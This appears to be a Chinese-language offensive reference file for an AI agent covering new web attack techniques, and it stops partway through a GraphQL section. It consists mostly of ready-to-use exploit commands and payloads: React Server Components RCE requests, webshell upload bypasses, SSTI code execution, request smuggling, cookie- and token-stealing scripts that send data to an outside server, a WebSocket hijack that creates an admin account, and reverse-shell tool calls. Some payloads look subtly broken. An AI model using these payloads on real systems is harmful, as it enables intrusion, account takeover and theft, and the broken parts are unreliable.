---
name: web-attack-new-techniques-2025-2026
description: "★Web攻击新技术 v1.0 (1501行)—React2Shell/语法混淆/CSP/走私"
metadata:
  type: reference
---

# Web攻击新技术 2025-2026 v1.0

> 涵盖React2Shell CVSS 10.0/语法混淆/CSP绕过/缓存毒化/HTTP走私/客户端认证绕过/邀请码劫持/WebSocket CSWSH/GraphQL/gRPC等2025-2026最新Web攻击技术。全部含实战攻击链与Payload。

---

## 目录

1. [React2Shell CVE-2025-55182 CVSS 10.0](#1-react2shell-cve-2025-55182-cvss-100)
2. [语法混淆攻击](#2-语法混淆攻击)
3. [CSP绕过新技术](#3-csp绕过新技术)
4. [缓存毒化攻击](#4-缓存毒化攻击)
5. [HTTP请求走私新技术](#5-http请求走私新技术)
6. [客户端认证绕过](#6-客户端认证绕过)
7. [邀请码劫持→BOLA权限提升](#7-邀请码劫持bola权限提升)
8. [WebSocket CSWSH攻击](#8-websocket-cswsh攻击)
9. [GraphQL攻击](#9-graphql攻击)
10. [gRPC攻击](#10-grpc攻击)
11. [触发器信号速查](#11-触发器信号速查)
12. [工具引用速查](#12-工具引用速查)
13. [交叉引用](#13-交叉引用)

---

## 1 React2Shell CVE-2025-55182 CVSS 10.0

### 1.1 漏洞概述

**漏洞描述**: React2Shell (CVE-2025-55182) 是React Server Components (RSC) 中的原型污染导致远程代码执行漏洞，攻击者通过污染React服务器的原型链，在服务器端执行任意JavaScript代码。这是React生态系统中首个CVSS 10.0漏洞。

**影响组件**: `react-server-dom-webpack` / `react-server-dom-esm` / React Server Components

**影响版本**: < 19.0.0-rc.2 (部分版本)

**CVSS**: 10.0 (Critical)

**CVE**: CVE-2025-55182

**PoC状态**: 已公开，PoC在各安全研究平台发布

**关键词**: `React2Shell` | `Server Components` | `RSC` | `prototype pollution` | `server-side RCE`

### 1.2 触发信号

| 信号 | 检测方式 |
|------|----------|
| `__next_rsc__` | 页面源码/网络请求 |
| `RSC:` 或 `Next.js` Header | HTTP响应头 |
| `X-RSC` Header | HTTP响应头 |
| `/_next/data/` | 目录探测 |
| `react-server-dom` | JavaScript bundle分析 |
| `__rsc` | DOM属性检查 |
| `/** @react-refresh */` | JS源码搜索 |
| `"use client"` / `"use server"` | Next.js 13+ 检测 |
| `_rsc=1` | URL参数特征 |
| `Next-Router-Scroll` | Cookie检测 |
| `.next/server` | 路径枚举 |
| `Server Actions` | HTML `form` action属性包含`/actions/` |

### 1.3 攻击链

**步骤1: 识别目标使用React Server Components**

```bash
# 检测RSC特征
curl -s -I "https://example.com" | grep -i "rsc\|next\|react"

# 检测Next.js版本
curl -s "https://example.com/__nextjs_original-stack-frame" -X POST

# 检查RSC Payload端点
curl -s "https://example.com/" -H "RSC: 1" | head -20
```

**步骤2: 原型污染注入**

```javascript
// 原型污染Payload构造
const payload = {
  "__proto__": {
    "shell": "id",
    "isAdmin": true,
    "command": "id > /tmp/pwned"
  },
  // 或通过数组污染
  "constructor": {
    "prototype": {
      "exec": "require('child_process').execSync('id').toString()"
    }
  }
};

// 通过RSC流注入
/*
  RSC数据格式:
  0:I{"id":"...","chunks":[...],"name":"..."}
  1:J{"__proto__":{"shell":"id"}}
  2:E{"id":"...","name":"..."}
*/
```

**步骤3: 发送恶意RSC请求**

```bash
# RSC协议层注入
curl -s -X POST "https://example.com/" \
  -H "Content-Type: text/x-rsc" \
  -H "RSC: 1" \
  -H "Next-Action: poll" \
  -d '{"__proto__":{"shell":"id"},"action":"__proto__"}'

# SSR原型污染
curl -s "https://example.com/" \
  -H "RSC: 1" \
  -H "Content-Type: application/json" \
  -d '{
    "__proto__": {
      "command": "require(\"child_process\").execSync(\"id\")",
      "cmd": "id"
    }
  }'
```

**步骤4: Server Actions利用**

```bash
# 通过Server Action触发
curl -s -X POST "https://example.com/server-action" \
  -H "Content-Type: application/json" \
  -d '{
    "action": "someAction",
    "__proto__": {
      "$$typeof": "Symbol(react.server.reference)",
      "file": "child_process",
      "method": "execSync",
      "args": ["id"]
    }
  }'
```

**步骤5: RSC流数据注入**

```bash
# RSC流格式注入 - 直接构造RSC响应格式
# 格式: id:type{"payload"}
# J = 引用类型, I = 模块引用, E = 元素, S = 字符串
echo -n '0:I{"id":"child_process","chunks":["child_process"],"name":"execSync","async":true}
1:E{"id":"0","bound":[["id"]]}' | curl -s -X POST "https://example.com/" \
  -H "Content-Type: text/x-rsc" \
  --data-binary @-
```

### 1.4 检测与验证

```bash
# 检测是否使用RSC
curl -s "https://example.com/" -H "RSC: 1" -H "Accept: text/x-rsc" | file -

# 原型污染探测
curl -s -X POST "https://example.com/" \
  -H "Content-Type: application/json" \
  -d '{"__proto__":{"test":"polluted"},"constructor":{"prototype":{"test":"polluted"}}}'

# 响应分析
curl -s -I "https://example.com/" | grep -i "rsc\|react\|next\|server"
```

### 1.5 工具利用

```bash
# 使用专用扫描器
python3 react2shell_scanner.py -u https://example.com

# 完整利用
python3 react2shell_exploit.py -u https://example.com \
  --lhost example.com --lport 8888 \
  --cmd "id"

# 反向Shell
python3 react2shell_exploit.py -u https://example.com \
  --revshell example.com:8888
```

### 1.6 参考资料

- CVE: CVE-2025-55182
- 相关CVE: CVE-2025-43864 (React Router), CVE-2025-55300 (Komari)
- 参考: [[prototype-pollution-rce-skill]] [[prototype-pollution-to-rce-chain]]

---

## 2 语法混淆攻击

### 2.1 filename*=UTF-8'' 绕过

**漏洞描述**: HTTP `Content-Disposition` 头中使用 `filename*=UTF-8''` 语法导致的文件上传绕过。Web框架解析 `filename` 和 `filename*` 的方式不同，导致上传可执行文件。

**触发信号**: `Content-Disposition` | `filename*=` | `UTF-8''` | `multipart/form-data` | 文件上传

**攻击链**:

```bash
# 使用filename* 绕过扩展名检查
curl -k -X POST "https://example.com/upload" \
  -F "file=@shell.jsp;filename*=UTF-8''shell.jsp;filename=test.txt"

# filename* 和 filename 不一致
curl -k -X POST "https://example.com/upload" \
  -H "Content-Type: multipart/form-data; boundary=---BOUNDARY" \
  --data-binary $'-----BOUNDARY\r\nContent-Disposition: form-data; name="file"; filename="safe.txt"; filename*=UTF-8\'\'shell.jsp\r\nContent-Type: application/octet-stream\r\n\r\n<%25Runtime.getRuntime().exec("whoami");%25>\r\n-----BOUNDARY--\r\n'
```

**变体**:
```bash
# RFC 5987 encoded filename
curl -k -X POST "https://example.com/upload" \
  -F "file=@shell.jsp;filename*=UTF-8''%73%68%65%6C%6C%2E%6A%73%70"

# 多filename参数
curl -k -X POST "https://example.com/upload" \
  --form 'file=@shell.jsp;filename=test.txt;filename*=UTF-8''shell.aspx'
```

**检测**:
```bash
# 检测是否解析filename*
curl -v -k -X POST "https://example.com/upload" \
  -F "file=@test.txt;filename*=UTF-8''test.asp" 2>&1 | grep -i "location\|filename"
```

---

### 2.2 PHP parse_url() 端口归一化绕过

**漏洞描述**: PHP的 `parse_url()` 函数在处理URL端口时的归一化差异绕过安全校验。某些情况下 `parse_url('http://example.com:80')` 和实际HTTP库解析的目标不同，导致SSRF/URL校验绕过。

**触发信号**: `parse_url` | `filter_var` | `FILTER_VALIDATE_URL` | `parse_url` | URL校验绕过

**攻击链**:

```bash
# PHP parse_url端口归一化差异
curl -k "http://example.com/ssrf?url=http://<IP>:80#@example.com/"

# 端口覆盖绕过
curl -k "http://example.com/ssrf?url=http://example.com:80@<IP>:8080/admin"

# URL解析差异利用
curl -k "http://example.com/ssrf?url=http://<IP>:80\@example.com/"

# 利用端口归一化
# PHP parse_url('http://example.com:80') -> host=example.com
# curl解析 -> 实际访问127.0.0.1:80
curl -k "http://example.com/redirect?url=http://example.com:80%00@<IP>:8080"
```

---

### 2.3 Unicode \N{DOLLAR SIGN} SSTI绕过

**漏洞描述**: 利用Unicode名称转义序列 `\N{DOLLAR SIGN}` 绕过SSTI模板引擎过滤。这种方法特别适用于基于Python的模板引擎（Jinja2等）和PHP Twig。

**触发信号**: `SSTI` | `{{` | `{%` | `#{` | `\N{` | Unicode绕过

**攻击链**:

```bash
# Jinja2 - Unified名称转义绕过
# 原始: {{config}}
# 绕过: \N{LEFT CURLY BRACKET}\N{LEFT CURLY BRACKET}config\N{RIGHT CURLY BRACKET}\N{RIGHT CURLY BRACKET}

# Jinja2 RCE
curl -k -X POST "https://example.com/render" \
  -d "template=\N{LEFT CURLY BRACKET}\N{LEFT CURLY BRACKET}config\N{RIGHT CURLY BRACKET}\N{RIGHT CURLY BRACKET}"

# Twig RCE绕过
# Twig {{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
# Unicode版本
curl -k -X POST "https://example.com/template" \
  -d 'name='\N{U+0024}\N{U+007B}_self.env.registerUndefinedFilterCallback("exec")\N{U+007D}\N{U+007B}_self.env.getFilter("id")\N{U+007D}''

# Jinja2 RCE (Unicode绕过过滤器)
curl -k -X POST "https://example.com/render" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode 'template=\N{DOLLAR SIGN}\N{LEFT CURLY BRACKET}cycler.__init__.__globals__.os.popen("id").read()\N{RIGHT CURLY BRACKET}\N{DOLLAR SIGN}\N{LEFT CURLY BRACKET}end\N{RIGHT CURLY BRACKET}'
```

**其他Unicode绕过**:
```
# 可绕过WAF检测的Unicode SSTI Payload
{{config}}  -> {{config}}
｛｛config｝｝ -> {{config}} (fullwidth)
\x7B\x7Bconfig\x7D\x7D -> {{config}} (hex)
```

**检测**:
```bash
curl -k -X POST "https://example.com/render" \
  --data-urlencode 'name=\N{DOLLAR SIGN}\N{LEFT CURLY BRACKET}7*7\N{RIGHT CURLY BRACKET}'
# 响应中包含49 -> SSTI存在
```

---

### 2.4 编码绕过组合

**攻击链**:
```bash
# Double URL编码
curl -k "http://example.com/ssrf?url=%2568%2574%2574%2570%253a//<IP>:8080"

# Unicode在URL中
curl -k "http://example.com/redirect?url=http://<IP>:8080%2f..%2f..%2fadmin"

# 混合编码
curl -k -X POST "https://example.com/search" \
  -H "Content-Type: application/json" \
  -d '{"query":"\\u0073\\u0065\\u006c\\u0065\\u0063\\u0074 1,2,3"}'
```

---

## 3 CSP绕过新技术

### 3.1 WebRTC DataChannel 窃取器 (CSP无法阻止)

**漏洞描述**: CSP(内容安全策略)无法控制WebRTC DataChannel连接，攻击者利用WebRTC DataChannel建立与外部服务器的连接，绕过CSP限制窃取数据。

**关键原理**: CSP的 `connect-src` 和 `default-src` 不控制WebRTC DataChannel的STUN/TURN连接。

**触发信号**: `CSP` | `Content-Security-Policy` | `WebRTC` | `DataChannel` | `RTCPeerConnection`

**攻击链**:

```html
<!-- 绕过CSP的WebRTC数据窃取器 -->
<script>
// 创建RTCPeerConnection
const pc = new RTCPeerConnection({
  iceServers: [{
    urls: ['turn:example.com:3478'],
    username: 'exfil',
    credential: 'data'
  }]
});

// 创建DataChannel
const dc = pc.createDataChannel('exfil');

dc.onopen = () => {
  // 窃取Cookie
  dc.send(JSON.stringify({
    cookies: document.cookie,
    localStorage: JSON.stringify(localStorage),
    sessionStorage: JSON.stringify(sessionStorage),
    url: window.location.href
  }));
};

// 添加ICE候选触发连接
pc.createOffer().then(offer => pc.setLocalDescription(offer));
</script>
```

**窃取器增强**:
```javascript
// 自动收集所有敏感数据
(function() {
  const data = {
    cookies: document.cookie,
    localStorage: Object.entries(localStorage).reduce((acc, [k, v]) => {
      if (k.match(/token|key|secret|password|auth|session/i)) acc[k] = v;
      return acc;
    }, {}),
    sessionStorage: Object.entries(sessionStorage).reduce((acc, [k, v]) => {
      if (k.match(/token|key|secret|password|auth|session/i)) acc[k] = v;
      return acc;
    }, {}),
    innerHTML: document.body.innerHTML.substring(0, 5000),
    forms: Array.from(document.forms).map(f => ({
      action: f.action,
      inputs: Array.from(f.elements).map(e => ({name: e.name, type: e.type}))
    })),
    url: window.location.href,
    referrer: document.referrer
  };

  // 使用DataChannel外带 - CSP无法阻止
  const pc = new RTCPeerConnection({iceServers: [{urls: 'turn:example.com:3478'}]});
  const ch = pc.createDataChannel('ex');
  ch.onopen = () => ch.send(JSON.stringify(data));
  pc.createOffer().then(o => pc.setLocalDescription(o));
})();
```

**STUN/TURN服务器指纹提取**:
```javascript
// 通过STUN请求泄露内网IP (不受CSP控制)
const pc = new RTCPeerConnection({iceServers: [{urls: 'stun:example.com:19302'}]});
pc.createDataChannel('');
pc.createOffer().then(o => pc.setLocalDescription(o));
pc.onicecandidate = e => {
  if (e.candidate) {
    fetch('https://example.com/ip?c=' + e.candidate.candidate);
  }
};
```

---

### 3.2 Nonce泄露 via CSS + 浏览器缓存

**漏洞描述**: 利用CSS选择器和浏览器缓存特性窃取CSP nonce值，一旦获取nonce即可执行任意内联脚本。

**关键原理**: 
- CSS `@import` / `background-image` 等选择器可探测页面变化
- 利用缓存行为判断字符值
- `:has()` 选择器可实现精确字符匹配

**攻击链**:

```html
<!-- 利用CSS攻击窃取nonce -->
<!-- 步骤1: 注入CSS探测nonce字符 -->
<style>
@import url('https://example.com/leak?nonce-chars=ab');
/* 使用:has() 选择器探测nonce值 */
script[nonce^="a"] { background: url(https://example.com/nonce?c=a); }
script[nonce^="b"] { background: url(https://example.com/nonce?c=b); }
script[nonce^="c"] { background: url(https://example.com/nonce?c=c); }
</style>

<!-- 步骤2: 批量字符探测 (自动化) -->
<!-- 利用属性选择器逐字符泄漏 -->
```

**自动化CSS非字符注入**:
```html
<style>
/* 逐字符探测nonce - 每个字符触发一次请求 */
script[nonce$="a"] { --a: url(https://example.com/leak?p=a); }
script[nonce$="b"] { --a: url(https://example.com/leak?p=b); }
/* ... 所有字符 ... */
script[nonce$="0"] { --a: url(https://example.com/leak?p=0); }
script[nonce$="9"] { --a: url(https://example.com/leak?p=9); }

/* 使用@property + 滚动条进度 */
@import url(https://example.com/scroll?progress=1);
</style>
```

**利用泄露nonce执行XSS**:
```html
<script nonce="LEAKED_NONCE">
// 一旦获取nonce即可以任意执行
new Image().src = 'https://example.com/steal?cookie=' + document.cookie;
</script>
```

---

### 3.3 JSONP CSP绕过

**漏洞描述**: 当CSP策略允许 `script-src` 包含特定可信域时，利用该域存在的JSONP端点绕过CSP执行JavaScript。

**触发信号**: `callback` | `jsonp` | `script-src` | CSP白名单

**攻击链**:

```bash
# 步骤1: 查找CSP允许的域
curl -s -I "https://example.com" | grep -i "content-security-policy"

# 步骤2: 利用可信域JSONP端点
# 常见JSONP端点
# example.com: /gen_204?callback=
# example.com: /plugins/like.php?callback=
# github.com: /repos?callback=
# aliyun.com: /api?callback=
# example.com: /api?callback=

# 步骤3: 构造绕过PoC
```

```html
<!-- 绕过CSP使用JSONP -->
<script src="https://example.com/ajax/services/search/web?v=1.0&q=test&callback=alert(1)"></script>

<!-- 示例 - 假设allow-scripts来自可信域-->
<script src="https://example.com/jsonp?callback=eval(atob('BASE64_ENCODED_PAYLOAD'))"></script>
```

**JSONP泄露检测**:
```bash
# 检测JSONP端点
for dom in $(cat csp_allowed_domains.txt); do
  for endpoint in "/api?callback=test" "/jsonp?callback=test" "/callback?callback=test"; do
    response=$(curl -s "https://$dom$endpoint")
    if echo "$response" | grep -qi "test("; then
      echo "[JSONP] $dom$endpoint"
    fi
  done
done
```

---

## 4 缓存毒化攻击

### 4.1 Cloudflare 94-Header溢出

**漏洞描述**: Cloudflare CDN在处理大量自定义Header时的缓存解析漏洞，攻击者可利用94+个Header的数量溢出导致缓存投毒。

**影响**: Cloudflare CDN (部分配置)

**触发信号**: `cf-cache` | `cloudflare` | `CDN` | `CF-Ray` | `cache poisoning`

**攻击链**:

```bash
# 步骤1: 发送大量Header淹没CDN
curl -k "https://example.com/static/file.js" \
  -H "X-Cache-Test-1: $(python3 -c "print('A'*1000)")" \
  -H "X-Cache-Test-2: $(python3 -c "print('A'*1000)")" \
  -H "X-Cache-Test-3: $(python3 -c "print('A'*1000)")" \
  # ... 重复多个Header ...

# 使用脚本生成大量Header
python3 -c "
import requests
headers = {f'X-Cache-{i}': 'A'*1000 for i in range(100)}
headers['Host'] = 'example.com'
r = requests.get('https://example.com/static/app.js', headers=headers)
print(f'Status: {r.status_code}')
print(f'Cache: {r.headers.get(\"CF-Cache-Status\")}')
"
```

**利用缓存投毒**:
```bash
# 注入恶意内容到缓存
curl -k "https://example.com/static/app.js" \
  -H "X-Forwarded-Host: example.com" \
  -H "X-Custom: $(python3 -c "print('X'*20000)")"

# 投毒响应
curl -k "https://example.com/static/lib.js" \
  -H "X-Forwarded-Proto: https" \
  -d '/* poisoned */alert(1)//'
```

---

### 4.2 React Router CVE-2025-43864 SPA模式DoS

**漏洞描述**: React Router存在CVE-2025-43864漏洞，通过SPA模式下的特殊URL可导致服务拒绝或异常行为。

**影响版本**: React Router < 6.28

**CVSS**: 7.5

**CVE**: CVE-2025-43864

**触发信号**: `react-router` | `React Router` | `SPA` | `createBrowserRouter`

**攻击链**:

```bash
# 路由注入触发递归/循环
curl -k "https://example.com/;/../../..//../../../"
curl -k "https://example.com/a/b/c/../../../a/b/c"
curl -k "https://example.com/%2e%2e/%2e%2e/%2e%2e/%2e%2e"

# path-to-regexp DoS
curl -k "https://example.com/profile/admin/admin/admin/admin/admin/admin/admin"

# 参数溢出
curl -k "https://example.com/search?q=$(python3 -c "print('A'*100000)")"
```

---

## 5 HTTP请求走私新技术

### 5.1 0.CL技术

**漏洞描述**: 利用 `Content-Length: 0` 与 `Transfer-Encoding: chunked` 的冲突变体 `0.CL` 技术进行请求走私。

**触发信号**: `HTTP smuggling` | `CL.TE` | `TE.CL` | `chunked` | `Content-Length` | `0.CL`

**攻击链**:

```bash
# 0.CL走私
curl -k -X POST "https://example.com/api" \
  -H "Transfer-Encoding: chunked" \
  -H "Content-Length: 0" \
  --data-binary $'0\r\n\r\nGET /admin HTTP/1.1\r\nHost: example.com\r\n\r\n'

# TE.CL变体 - 0长度TE + CL
curl -k -X POST "https://example.com/" \
  -H "Transfer-Encoding: chunked" \
  -H "Content-Length: 4" \
  --data-binary $'56\r\nGET /admin HTTP/1.1\r\nHost: internal\r\n\r\n0\r\n\r\n'
```

**检测**:
```bash
# 时序检测
time curl -s -X POST "https://example.com/" \
  -H "Transfer-Encoding: chunked" \
  --data-binary $'0\r\n\r\n' -o /dev/null -w "%{time_total}"

# 响应差异检测
curl -s -X POST "https://example.com/" \
  -H "Transfer-Encoding: chunked" \
  -H "Content-Length: 0" \
  --data-binary "0\r\n\r\n" -D -
```

---

### 5.2 Chunked扩展解析攻击

**漏洞描述**: 利用HTTP/1.1 chunked传输编码的扩展字段解析差异进行请求走私。

**攻击链**:

```bash
# chunked扩展解析
curl -k -X POST "https://example.com/api" \
  -H "Transfer-Encoding: chunked" \
  --data-binary $'5; extension=value\r\nhello\r\n0\r\n\r\n'

# 分块注释
curl -k -X POST "https://example.com/api" \
  -H "Transfer-Encoding: chunked" \
  --data-binary $'5; ignored=true\r\nhello\r\n0\r\n\r\n'

# 分块扩展中的走私
curl -k -X POST "https://example.com/api" \
  -H "Transfer-Encoding: chunked" \
  --data-binary $'0\r\nGET /admin HTTP/1.1\r\nHost: example.com\r\n\r\n'
```

---

### 5.3 Jetty引号字符串解析

**漏洞描述**: Jetty服务器处理HTTP Header中的引号字符串时存在解析差异，导致请求走私。

**影响**: Jetty 9.x, 11.x

**攻击链**:

```bash
# Jetty引号字符串走私
curl -k -X POST "https://example.com/" \
  -H "Transfer-Encoding: chunked" \
  -H 'Content-Type: application/x-www-form-urlencoded; charset="utf-8"' \
  --data-binary $'0\r\n\r\nGET /admin HTTP/1.1\r\nHost: example.com\r\n\r\n'

# Content-Length引号
curl -k -X POST "https://example.com/" \
  -H 'Content-Length: "0"' \
  -H "Transfer-Encoding: chunked" \
  --data-binary $'0\r\n\r\nGET /admin HTTP/1.1\r\nHost: example.com\r\nX-Ignore: '
```

---

### 5.4 H2.CL降级走私

**攻击链**:

```bash
# HTTP/2 -> HTTP/1.1 降级走私
cat > h2_smuggle.txt << 'EOF'
:method = POST
:path = /api
:authority = example.com
content-length = 0
transfer-encoding = chunked

0

GET /admin HTTP/1.1
Host: example.com

EOF

# 使用HTTP/2发送
curl --http2-prior-knowledge -k -X POST "https://example.com/" \
  -H "Content-Length: 0" \
  -H "Transfer-Encoding: chunked" \
  --data-binary $'0\r\n\r\nGET /admin HTTP/1.1\r\nHost: internal\r\n\r\n'
```

---

## 6 客户端认证绕过

### 6.1 localStorage.isUserLoggedIn()

**漏洞描述**: SPA应用仅通过前端 `localStorage` 标志判断用户是否已登录，可直接伪造绕过。

**触发信号**: `localStorage` | `isUserLoggedIn` | `isAuthenticated` | `token` | `Storage`

**攻击链**:

```javascript
// 直接设置localStorage
localStorage.setItem('isUserLoggedIn', 'true');
localStorage.setItem('isAdmin', 'true');
localStorage.setItem('role', 'admin');
localStorage.setItem('token', 'any_value');
localStorage.setItem('authenticated', 'yes');

// 通过控制台执行
// 或通过XSS自动执行
```

**自动化绕过**:
```javascript
// Chrome DevTools Console
// 检测所有可能的认证标志
const authFlags = [
  'isUserLoggedIn', 'isLoggedIn', 'isAuthenticated', 'isAuth',
  'loggedIn', 'authenticated', 'authorized', 'isAdmin',
  'role', 'userRole', 'token', 'accessToken', 'jwt',
  'session', 'sessionId', 'user', 'currentUser',
  'login', 'auth', 'permission', 'isAdminUser'
];

authFlags.forEach(flag => {
  if (localStorage.getItem(flag) !== null) {
    console.log(`Found auth flag: ${flag} = ${localStorage.getItem(flag)}`);
    // 绕过
    localStorage.setItem(flag, flag.includes('role') ? 'admin' : 'true');
  }
});
```

**Burp联动**:
```javascript
// 通过Burp注入脚本
// 使用Chrome MCP evaluate_script
```

**检测**:
```bash
# 检查localStorage使用
grep -r "localStorage" /path/to/webapp/static/js/*.js | grep -i "login\|auth\|admin"
```

---

### 6.2 sessionStorage绕过

**漏洞描述**: 类似localStorage，但sessionStorage在关闭标签后清空，一些应用可能依赖其判断会话状态。

**攻击链**:
```javascript
sessionStorage.setItem('authenticated', '1');
sessionStorage.setItem('role', 'admin');
sessionStorage.setItem('user', JSON.stringify({id: 1, role: 'admin'}));
```

---

### 6.3 Cookie-only认证绕过

**漏洞描述**: 应用仅检查Cookie是否存在，不验证其有效性。

**攻击链**:
```javascript
// 设置任意Cookie
document.cookie = "session=anyvalue; path=/";
document.cookie = "token=injected; path=/";
document.cookie = "auth=true; path=/";
document.cookie = "admin=true; path=/";

// 刷新页面检查是否绕过
location.reload();
```

---

### 6.4 URL参数认证绕过

**漏洞描述**: SPA应用通过URL参数控制认证状态。

**攻击链**:
```bash
# 探索URL参数注入
curl -k "https://example.com/admin?isAdmin=true"
curl -k "https://example.com/dashboard?authenticated=true"
curl -k "https://example.com/settings?role=admin"
curl -k "https://example.com/#/admin?isLoggedIn=true"
curl -k "https://example.com/admin?token=bypass"

# 检测前端代码
grep -r "window.location\|searchParams\|URLSearchParams" /path/to/static/js/
```

---

## 7 邀请码劫持→BOLA权限提升

### 7.1 漏洞概述

**漏洞描述**: 邀请码系统存在的漏洞链，攻击者可利用邀请码生成/验证机制中的BOLA(Broken Object Level Authorization)漏洞，实现权限提升。

**典型场景**: 邀请码生成、邀请链接、注册验证、团队邀请、项目共享

**触发信号**: `invite` | `invitation` | `邀请` | `code` | `referral` | `referrer` | `share link`

**攻击链**:

```bash
# 阶段1: 枚举/预测邀请码
curl -k "https://example.com/api/invite/validate?code=INVITE-001"
curl -k "https://example.com/api/invite/validate?code=INVITE-002"
curl -k "https://example.com/api/invite/validate?code=ADMIN-INVITE"
curl -k "https://example.com/api/invite/validate?code=000000"

# 批量枚举
for i in $(seq -w 1 1000); do
  resp=$(curl -s "https://example.com/api/invite/validate?code=INVITE-$i")
  if echo "$resp" | grep -q "valid\|success\|ok"; then
    echo "[FOUND] INVITE-$i"
  fi
done
```

**阶段2: BOLA利用 - 访问他人邀请码资源**:
```bash
# 通过IDOR访问其他用户的邀请码
curl -k "https://example.com/api/user/invite/123"
curl -k "https://example.com/api/user/invite/124"
curl -k "https://example.com/api/user/invite/125"

# 批量BOLA扫描
for uid in $(seq 1 100); do
  code=$(curl -s "https://example.com/api/user/$uid/invite-code")
  if [ -n "$code" ] && [ "$code" != "null" ]; then
    echo "[BOLA] User $uid invite code: $code"
  fi
done
```

**阶段3: 权限提升**:
```bash
# 使用管理员邀请码注册管理员账号
curl -k -X POST "https://example.com/api/register" \
  -H "Content-Type: application/json" \
  -d '{
    "username": "hacker",
    "password": "Hacker123!",
    "invite_code": "STOLEN_ADMIN_INVITE_CODE",
    "role": "admin"
  }'

# 使用邀请码加入高权限团队
curl -k -X POST "https://example.com/api/team/join" \
  -H "Authorization: Bearer USER_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"invite_code": "TEAM-ADMIN-001"}'
```

**阶段4: 未授权邀请码生成**:
```bash
# 普通用户生成管理权限邀请码
curl -k -X POST "https://example.com/api/invite/generate" \
  -H "Authorization: Bearer USER_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "role": "admin",
    "max_uses": -1,
    "expires_in": "9999-12-31"
  }'

# 批量生成
for i in $(seq 1 10); do
  curl -k -X POST "https://example.com/api/invite/generate" \
    -H "Authorization: Bearer USER_TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"role\":\"admin\",\"max_uses\":100}"
done
```

---

## 8 WebSocket CSWSH攻击

### 8.1 CVE-2025-55300 Komari CVSS 8.6

**漏洞描述**: WebSocket跨站劫持(CSWSH)允许攻击者从恶意网站发起跨域WebSocket连接，窃取数据或执行操作。CVE-2025-55300是最新相关漏洞。

**影响**: Komari框架 < 2025.12

**CVE**: CVE-2025-55300

**CVSS**: 8.6 (High)

**触发信号**: `WebSocket` | `ws://` | `wss://` | `CSWSH` | `Cross-Site WebSocket Hijack`

**攻击链**:

```html
<!-- HTML PoC - CSWSH攻击页面 -->
<html>
<body>
<script>
// 步骤1: 建立跨域WebSocket连接
const ws = new WebSocket('wss://example.com/ws');

ws.onopen = () => {
  // 步骤2: 发送操作指令
  ws.send(JSON.stringify({
    action: 'getUsers',
    params: {}
  }));

  // 步骤3: 通过管理员连接执行操作
  ws.send(JSON.stringify({
    action: 'createAdmin',
    params: {
      username: 'evil',
      password: 'Evil123!',
      role: 'admin'
    }
  }));
};

ws.onmessage = (event) => {
  // 步骤4: 窃取数据
  const data = JSON.parse(event.data);
  fetch('https://example.com/steal', {
    method: 'POST',
    mode: 'no-cors',
    body: JSON.stringify(data)
  });
};
</script>
</body>
</html>
```

**Origin绕过探测**:
```bash
# 检测是否验证Origin
python3 -c "
import websocket
# 不发送Origin头
ws = websocket.create_connection('wss://example.com/ws')
ws.send('{\"action\":\"ping\"}')
print(ws.recv())
ws.close()
"

# 发送伪造Origin
curl -k -X GET -H "Upgrade: websocket" \
  -H "Connection: Upgrade" \
  -H "Sec-WebSocket-Version: 13" \
  -H "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==" \
  -H "Origin: https://example.com" \
  "https://example.com/ws"
```

**自动化CSWSH**:
```python
# Python CSWSH自动化脚本
import asyncio
import websockets
import requests

async def cswsh_attack(target_ws, attacker_server):
    async with websockets.connect(target_ws, origin='https://example.com') as ws:
        # 发送恶意操作
        await ws.send('{"action":"getSensitiveData"}')
        response = await ws.recv()
        # 外带数据
        requests.post(f'{attacker_server}/exfil', data={'data': response})
        print(f'Exfiltrated: {response}')

asyncio.run(cswsh_attack('wss://example.com/ws', 'https://example.com'))
```

---

### 8.2 Private Network Access绕过

**漏洞描述**: 浏览器私有网络访问(PNA)保护可能被绕过，允许公开网页连接内网WebSocket服务。

**攻击链**:

```html
<script>
// PNA绕过尝试 - 通过DNS重绑定
const ws = new WebSocket('ws://<IP>:8080/ws');

// 利用302重定向绕过
const xhr = new XMLHttpRequest();
xhr.open('GET', 'https://example.com/redirect?url=ws://internal:8080/ws');
xhr.send();

// 利用CSP允许的域名
const ws = new WebSocket('wss://example.com/proxy/ws');
ws.onopen = () => ws.send(JSON.stringify({target: 'internal:6379', command: 'INFO'}));
</script>
```

---

## 9 GraphQL攻击

### 9.1 Introspection滥用

**漏洞描述**: GraphQL introspection查询未在生产环境禁用，导致攻击者可获取完整的API Schema。

**触发信号**: `graphql` | `/graphql` | `/api` | `__schema` | `__type` | `introspection`

**攻击链**:

```bash
# 基础Introspection查询
curl -k -X POST "https://example.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{__schema{types{name fields{name type{name kind}}}}}"}'

# 完整Schema提取
curl -k -X POST "https://example.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{
    "query": "query IntrospectionQuery {
      __schema {
        queryType { name }
        mutationType { name }
        types {
          ...FullType
        }
      }
    }
    fragment FullType on __Type {
      kind name description
      fields(includeDeprecated: true) {
        name description args { ...InputValue }
        type { ...TypeRef }
      }
      enumValues(includeDeprecated: true) { name }
    }
    fragment InputValue on __InputValue {
      name type { ...TypeRef }
    }
    fragment TypeRef on __Type {
      kind name ofType { kind name ofType { kind name ofType { kind name } } }
    }"
  }'
```

**自动化**:
```bash
# 使用graphql-ide
npx get-graphql-schema https://example.com/graphql > schema.graphql

# 使用graphw00f
python3 graphw00f.py -t https://example.com/graphql

# 使用InQL (Burp插件)
# Burp -> Extensions -> InQL Scanner
```

---

### 9.2 Field Suggestion泄漏

**漏洞描述**: 当查询不存在的字段时，某些GraphQL实现会返回相似字段建议，暴露可用字段名。

**攻击链**:

```bash
# 触发字段建议
curl -k -X POST "https://example.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ admn { id } }"}'

# 系统会返回: "Cannot query field 'admn' on type 'Query'. Did you mean 'admin'?"

# 利用建议提取字段
curl -k -X POST "https://example.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ passwrd { id } }"}'
# -> "Did you mean 'password'?"

curl -k -X POST "https://example.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ secrit { id } }"}'
